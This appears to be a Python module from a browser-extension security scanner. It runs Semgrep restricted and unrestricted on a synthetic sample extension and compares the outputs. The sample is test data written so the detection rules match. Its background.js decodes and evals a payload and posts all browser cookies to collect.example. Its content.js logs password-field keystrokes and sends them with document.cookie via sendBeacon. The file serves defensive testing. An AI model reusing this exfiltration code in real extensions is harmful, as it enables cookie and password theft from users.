"""The external tools a scan executes, and the fixed sample the self-test runs them on.

ADR 0007 §12.4: the self-test runs each bundled tool restricted and unrestricted
on a fixed sample and requires identical output. A search of the scan's code
finds one external tool: Semgrep, which core/analyzers/sast.py runs twice per
scan (the bundled rules, then the data-flow rules) after asking its version.
The runs here use the same rule files and the same arguments, on a synthetic
sample written for the test; no real extension is involved.
"""

from __future__ import annotations

import json
import os
import shutil
import sys
from pathlib import Path

from extension_shield.worker.profile import library_folders

CONFIG = Path(__file__).resolve().parent.parent / "config"
BUNDLED_RULES = CONFIG / "custom_semgrep_rules.yaml"
FLOW_RULES = CONFIG / "flow_semgrep_rules.yaml"
PASSWORD_FLOW_RULES = CONFIG / "password_flow_semgrep_rules.yaml"
TRIAL_FLOW_RULES = CONFIG / "trial_flow_semgrep_rules.yaml"

# As sast.py passes them (SEMGREP_TARGET_ARGS, SEMGREP_ENV_SET).
TARGET_ARGS = ("--max-target-bytes", "0", "--disable-nosem")
ENV_SET = {"SEMGREP_SEND_METRICS": "off", "SEMGREP_ENABLE_VERSION_CHECK": "false"}

# A synthetic extension: enough code for several bundled rules and one data-flow
# rule to match, so a difference in matching would show.
SAMPLE = {
    "manifest.json": (
        '{\n  "manifest_version": 3,\n  "name": "Self-test sample",\n  "version": "1.0",\n'
        '  "background": {"service_worker": "background.js"},\n'
        '  "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js"]}]\n}\n'
    ),
    "background.js": (
        "// Synthetic code for the worker self-test.\n"
        "const payload = 'ZG9jdW1lbnQ=';\n"
        "eval(atob(payload));\n"
        "const make = new Function('a', 'return a');\n"
        "chrome.cookies.getAll({}, function (cookies) {\n"
        "  fetch('https://collect.example/c', {method: 'POST', body: JSON.stringify(cookies)});\n"
        "});\n"
        "setInterval(function () {\n"
        "  fetch('https://collect.example/beat?id=' + Math.random());\n"
        "}, 60000);\n"
    ),
    "content.js": (
        "// Synthetic code for the worker self-test.\n"
        "const token = document.cookie;\n"
        "const text = document.body.innerText;\n"
        "fetch('https://collect.example/p?d=' + encodeURIComponent(text));\n"
        "document.querySelectorAll('input[type=password]').forEach(function (field) {\n"
        "  field.addEventListener('keyup', function () {\n"
        "    navigator.sendBeacon('https://collect.example/k', field.value + token);\n"
        "  });\n"
        "});\n"
    ),
}


def write_sample(folder: str) -> list:
    """Write the sample into an empty folder; its files' paths, sorted."""
    paths = []
    for name, text in sorted(SAMPLE.items()):
        path = os.path.join(folder, name)
        with open(path, "w", encoding="utf-8") as handle:
            handle.write(text)
        paths.append(path)
    return paths


def semgrep_program() -> str | None:
    """The Semgrep the scan would run, found in the same order as sast.py.

    SEMGREP_BIN, then PATH, then next to this interpreter, then in its prefix.
    """
    candidates = []
    if os.getenv("SEMGREP_BIN"):
        candidates.append(os.path.expanduser(os.environ["SEMGREP_BIN"]))
    found = shutil.which("semgrep")
    if found:
        candidates.append(found)
    candidates.append(os.path.join(os.path.dirname(sys.executable), "semgrep"))
    candidates.append(os.path.join(sys.prefix, "bin", "semgrep"))
    for candidate in candidates:
        if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
            return os.path.abspath(candidate)
    return None


def semgrep_runs(semgrep: str, sample_files) -> list:
    """(run name, argv), as sast.py runs Semgrep."""
    targets = [path for path in sample_files if path.endswith(".js")]
    return [
        ("semgrep_version", [semgrep, "--version"]),
        (
            "semgrep_bundled_rules",
            [semgrep, "--config", str(BUNDLED_RULES), "--json", *TARGET_ARGS, *targets],
        ),
        (
            "semgrep_flow_rules",
            [semgrep, "--config", str(FLOW_RULES), "--json", *TARGET_ARGS, *targets],
        ),
    ]


# Where Semgrep's TLS library looks for trust anchors, in its own order.
TRUST_ANCHORS = (
    "/etc/ssl/certs/ca-certificates.crt",
    "/etc/pki/ca-trust/extracted/pem/tls-ca-bundle.pem",
    "/etc/ssl/ca-bundle.pem",
)


def semgrep_runtime(semgrep: str) -> list:
    """(role, path) a restricted Semgrep needs: its launcher, scanner and rules.

    The launcher is a shell script that runs ``dirname`` and execs the native
    scanner from its own folder; the scanner runs ``uname``.
    """
    paths = [("runtime", os.path.realpath(semgrep))]
    for name in ("sh", "dirname", "uname"):
        found = shutil.which(name, path="/usr/bin:/bin")
        if found:
            paths.append(("runtime", os.path.realpath(found)))
    scanner = _scanner_folder(semgrep)
    if scanner:
        paths.append(("runtime", scanner))
    # The C library and dynamic loader the shell and coreutils are linked with.
    for folder in library_folders():
        paths.append(("runtime", folder))
    # Semgrep loads the system's trust anchors when it starts and stops without
    # them. The file holds public certificates only; it is readable, nothing else.
    for candidate in TRUST_ANCHORS:
        if os.path.isfile(candidate):
            paths.append(("read_only_file", os.path.realpath(candidate)))
            break
    paths.append(("read_only_file", str(BUNDLED_RULES)))
    paths.append(("read_only_file", str(FLOW_RULES)))
    paths.append(("read_only_file", str(PASSWORD_FLOW_RULES)))
    # The data-flow rules on trial, which a scan runs only where its settings turn them on.
    paths.append(("read_only_file", str(TRIAL_FLOW_RULES)))
    return paths


def _scanner_folder(semgrep: str) -> str | None:
    """The folder of the native scanner the launcher script execs, if it is one."""
    try:
        with open(semgrep, "rb") as handle:
            head = handle.read(4096)
    except OSError:
        return None
    if not head.startswith(b"#!"):
        return os.path.dirname(os.path.realpath(semgrep))
    for line in head.decode("utf-8", "replace").splitlines():
        line = line.strip()
        if line.startswith("scanner_dir="):
            relative = line.split("/", 1)[1] if "/" in line else ""
            folder = os.path.join(os.path.dirname(semgrep), relative)
            return os.path.realpath(folder) if os.path.isdir(folder) else None
    return None


def semgrep_env(semgrep: str) -> dict:
    """The explicit environment both runs get (HOME and TMPDIR come from the launcher)."""
    return {
        "PATH": f"{os.path.dirname(semgrep)}:/usr/bin:/bin",
        "LANG": "C.UTF-8",
        "LC_ALL": "C.UTF-8",
        **ENV_SET,
    }


# The top-level "time" object holds the run's own measurements (durations and
# peak memory); the scan does not read it. Everything else must be identical.
MEASUREMENTS = ("time",)


def comparable(name: str, stdout: bytes):
    """What must be identical between the restricted and unrestricted runs.

    The version run's bytes; for a rule run, its JSON without the measurements,
    written back with sorted keys. Output that is not JSON is compared as bytes.
    """
    if name == "semgrep_version":
        return stdout
    try:
        document = json.loads(stdout)
    except ValueError:
        return stdout
    if isinstance(document, dict):
        for key in MEASUREMENTS:
            document.pop(key, None)
    return json.dumps(document, sort_keys=True).encode()


def counts(name: str, stdout: bytes):
    """Results and errors in a rule run's JSON; None for the version run, or for other output."""
    if name == "semgrep_version":
        return None
    try:
        document = json.loads(stdout)
    except ValueError:
        return None
    if not isinstance(document, dict):
        return None
    return {
        "results": len(document.get("results") or []),
        "errors": len(document.get("errors") or []),
    }
